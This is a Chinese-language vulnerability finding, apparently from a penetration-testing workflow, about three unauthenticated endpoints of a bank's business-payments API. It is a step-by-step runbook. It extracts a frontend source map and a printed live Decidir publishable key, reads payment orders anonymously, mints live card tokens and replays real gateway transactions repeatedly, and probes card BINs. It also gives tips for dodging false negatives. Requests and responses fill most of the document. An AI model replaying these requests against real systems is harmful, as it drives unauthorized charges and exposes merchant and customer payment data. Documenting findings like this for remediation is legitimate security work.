# business-payments 支付 API 三端点无会话鉴权（读支付单 / 创建支付 / 卡 BIN 校验）

## 结论
`https://business-payments.<TARGET>`（Go 后端，响应头 `x-source: bb`，Azure Front Door 前置）对以下三个端点**完全不校验会话、Cookie 或 Authorization**：

| # | 端点 | 方法 | 鉴权 | 实测 |
|---|------|------|------|------|
| 1 | `/payment/{uuid}` | GET | 无 | 200/237B 返回支付单业务数据（商户名、金额、商品描述、支付方式、分期选项）；不存在 → 404/31B |
| 2 | `/payment` | POST | 无 | 用真实 Decidir 卡 token → 200，返回 `payment_status` + 唯一递增 `decidir_id`（真实网关交易）；随机 token → 500；随机 payment_id → 404；无 401/403/Set-Cookie |
| 3 | `/check-payment-method/{bin6}?paymentMethod=CREDIT\|DEBIT` | GET | 无 | 200/66B 返回卡组织、借贷类型、分期能力；非法入参 → 400 |

API 契约来自同族前端 `pymes` 的公开 source map 还原（`src/actions/api`），其中同时暴露 Decidir publishable key。

## 前置条件
- 支付后端公网可达；Front Door 只把 `/payment*` 与 `/check-payment-method*` 前缀放行到后端，其余路径统一 403 + 1484B 拦截页。
- 一个已存在的支付单 UUID（v4，**不可枚举**）。来源：商户发给客户的支付链接/邮件、支付页 URL、历史 finding 中的样例。
- 可访问第三方收单网关 `https://live.decidir.com` 及公开 publishable key（本类前端 source map 的 `src/actions/api`，示例 `bd3863cfddde4ab9a937976c8a3c0ecc`）。
- 一张能通过 Luhn 的卡号即可（测试卡 `5299910010000015` / 12 / 30 / CVV 123 / holder JOHN DOE / dni 12345678）。
- 无需账号、Cookie、Authorization、验证码、CSRF、签名头。
- 出口走代理/代理池时必须 `curl --noproxy '*'`（Python 用 `requests(trust_env=False)`），否则代理页会造出假 200/假 404 —— 本类第一误报源。
- 请求间隔 ≥3s。

## 0) 还原 API 契约与 publishable key（可选，但能确认基址与参数形状）
```bash
# bundle 名从 pymes 首页 <script src="/static/js/main.<hash>.js"> 取，不要猜 hash
curl -sS --noproxy '*' -o main.js.map \
  'https://pymes.<TARGET>/static/js/main.eddca5a1.js.map'
# 200，1,874,677B，JSON 含 213 个 sourcesContent
```
在 `sourcesContent` 中找到 `src/actions/api`：
```js
axios.get(`${process.env.REACT_APP_ENVIRONMENT}/payment/${uuid}`)
axios.post(`${process.env.REACT_APP_ENVIRONMENT}/payment`, body)
axios.get(`${process.env.REACT_APP_ENVIRONMENT}/check-payment-method/${bin}?paymentMethod=${method}`)
```
`main.eddca5a1.js` 中该变量已内联为 `https://business-payments.<TARGET>`；同文件可见 Decidir publishable key。

## 1) 匿名读取支付单（核心判据）
```http
GET /payment/<PAYMENT_UUID> HTTP/1.1
Host: business-payments.<TARGET>
```
```http
HTTP 200 / 237B
{"payment_id":"<PAYMENT_UUID>","business_name":"<MERCHANT_NAME>","amount":"$ 350,00",
 "description":"<PRODUCT_DESC>","payment_method":"CREDIT",
 "payment_options":[{"installments":1,"share":"$ 350,00","total":"$ 350,00"}]}
```
无 `Set-Cookie`、无 401/403。`payment_options[].installments` 就是该单允许的分期上限，后续 POST 必须落在其中。

**判真要点 / 分叉对照**
- 回显中的 `payment_id` 与请求一致，且 `business_name`/`amount`/`description` 具备业务语义 → 非统一占位。
- 随机 v4 UUID → `404 31B {"message":"payment not found"}`。
- `GET /payment`、`GET /payment/` → `405`（`allow: POST`）；`GET /payment/abc` → 404 同型。
- 因此 200/404 是真实的存在性分叉，可作 oracle；但 UUID 为 v4，**不可枚举**。

## 2) 匿名创建支付 —— 走到真实收单网关

### 2a) 先确认请求已进入业务层（只用随机 token）
```http
POST /payment HTTP/1.1
Host: business-payments.<TARGET>
Content-Type: application/json

{"customer":{"id":"TEST HOLDER","email":"t@example.com"},
 "payment_id":"<PAYMENT_UUID>","token":"<RANDOM_UUID>","bin":"454545",
 "currency":"ARS","installments":1}
```
回显矩阵（同一 body，仅换字段）：

| 条件 | 回显 |
|------|------|
| payment_id 存在 + 随机 token | `500 35B {"message":"Internal Server Error"}`，无 401/403/Set-Cookie |
| payment_id 随机 | `404 31B {"message":"payment not found"}` |
| `installments` 传字符串 | `400 {"message":"invalid json format"}` |
| 缺必填字段 | `400 {"message":"invalid request body"}` |

**判据**：不存在任何鉴权拒绝，且随 `payment_id` 存在性出现 404/500 分叉 → 请求已进入业务处理层。500 不是"接口不可用"，而是"鉴权缺失"的证据（handler 在真正调网关前因无效 token 挂掉）。

### 2b) 自造真实 Decidir 卡 token（publishable key，15 分钟有效）
```http
POST https://live.decidir.com/api/v2/tokens HTTP/1.1
Content-Type: application/json
apikey: <DECIDIR_PUBLISHABLE_KEY>
X-Consumer-Username: <DECIDIR_PUBLISHABLE_KEY>

{"card_number":"5299910010000015","card_expiration_month":"12","card_expiration_year":"30",
 "security_code":"123","card_holder_name":"JOHN DOE",
 "card_holder_identification":{"type":"dni","number":"12345678"}}
```
```json
HTTP 201 {"id":"65a3593b-b51e-4b6f-acfa-7e358c67a8cf","status":"active","bin":"529991","date_due":"…+15min"}
```
publishable key 本身是公开物（前端就下发），不需要任何商户账号；产出的 token UUID 拿去填 POST 的 `token`，`bin` 填其前 6 位。

### 2c) 匿名驱动支付（核心判据）
```http
POST /payment HTTP/1.1
Host: business-payments.<TARGET>
Content-Type: application/json
Origin: https://pymes.<TARGET>

{"customer":{"id":"JOHN DOE","email":""},"payment_id":"<PAYMENT_UUID>",
 "token":"<TOKEN_UUID>","bin":"529991","currency":"ARS","installments":1}
```
```json
HTTP 200（约 3.1s）{"payment_status":"rejected","decidir_id":"1054727711"}
```
- `rejected` 是发卡方对测试卡的拒付结论，**不是接口失败**；换真实有效卡即 `approved` 并实际扣款。
- 3.1s 的响应时长本身就说明同步穿到了外部网关。

### 2d) 重入判据（证明逐笔真实，不是幂等占位）
新建 token 后同 body 再 POST 一次，第三次附加 `"amount":100`：
```
200 {"payment_status":"rejected","decidir_id":"1054744063"}
200 {"payment_status":"rejected","decidir_id":"1054911310"}
```
同一 payment_id 可无限重入，每次 `decidir_id` 唯一且递增 → 每笔都真的过了网关。等效于匿名第三方可对任意已知 UUID 的收款链接反复发起支付尝试并逐笔读取结果。

### 2e) 对照与失败形态
- `installments` 由服务端按 `payment_options` 校验、不透传：链接只提供 1 期时传 3 → `400 {"message":"invalid payment state"}`。
- 换 Visa `4507990000004905` 的 token → `500`（2/2，后端未处理该类卡的网关错误）。
- `GET /payment/{id}` 在支付前后**逐字节相同**（237B）且不含 status：状态只由 POST 回显，别指望读接口轮询。
- `amount` 可在 POST body 出现但不改变支付单本身金额。

## 3) 卡 BIN / 分期能力探测
```http
GET /check-payment-method/454545?paymentMethod=CREDIT HTTP/1.1
Host: business-payments.<TARGET>
```
```json
HTTP 200 / 66B
{"allowed":true,"name":"Visa","type":"CREDIT","installments":true}
```
| 入参 | 回显 |
|------|------|
| `550000?paymentMethod=CREDIT` | MasterCard |
| `340000?paymentMethod=CREDIT` | American Express |
| `604200?paymentMethod=CREDIT` | `{"allowed":false,"installments":false}`（Cabal 不允许） |
| `454545?paymentMethod=DEBIT` | `{"allowed":false}` |
| `000000` / 缺参 / 非数字 | `400 invalid request` |

该接口是支付创建前置校验的完整外部暴露，可匿名做卡种/借贷类型/分期能力探测。

## 边界与已证否
- **未读到客户账户资料/余额**：`payment UUID` 为 v4，不可枚举；本接口不是枚举面。
- **支付单自身状态不变**：匿名重放只产生新的网关交易，读接口 237B 逐字节不变 —— 不是"充值成功"，也不是幂等写入。
- 除 `/payment*` 与 `/check-payment-method*` 外，`/health` `/metrics` `/swagger` `/api-docs` `/openapi.json` `/merchants` `/refunds` `/webhooks` 及随机串全部 `403 + 1484B`（Azure Front Door 拦截页）→ 不存在其它匿名管理面。
- `/readiness` 在公网 FD 侧 403，需 AGW 源站 + `Host:` 旁路，另见条目 `brubank-business-payments-readiness-agw-host-bypass-info-lea`。
- 同批还原的 consent 侧（`create` 匿名 201、`cct` 403 `cct_disabled`、`confirmation` 500）与本节无关，见对应 consent 条目。

## 失败/误判的常见原因
1. 走了系统代理未加 `--noproxy '*'`：拿到代理页的假 200/假 404。必须核对 `content-length` 与 JSON 结构。
2. 拿随机 UUID 当 token 直接 POST，只看到 500 就判"接口已修复"：要先铸 live token 才能走到 200。
3. token 放置超过 15 分钟再用 → 500；每个重放样本都重新铸。
4. 试图枚举/猜测 payment UUID：全部 404，误判为"接口已修复"。
5. 看到 `rejected` 就当失败：`rejected` 是发卡方结论，`decidir_id` 才是打进网关的铁证。
6. 以为 `/check-payment-method` 需要登录态或先建单：直接 GET 即可。

## 证据与时间
- 2026-11-11 05:15–05:23 (UTC+8)，finding 945：三端点鉴权缺失 + BIN 矩阵 + 前缀白名单对照组，python3 requests 经平台 MITM 代理，间隔 ≥3.2s，日志 `probe1~9.log`、`pymes.map`、`consent.map`。
- 2026-11-11 21:05–21:12 ART（00:05–00:12Z），finding 958：Decidir live token 铸造 → 匿名 POST 200 + decidir_id 1054727711，重放 1054744063 / 1054911310；产物 `/opt/artex/data/tasks/13/i31537/{EVIDENCE.txt,post1.resp,tokens.json,again.jsonl,amt.jsonl,more.jsonl,matrix.jsonl}`。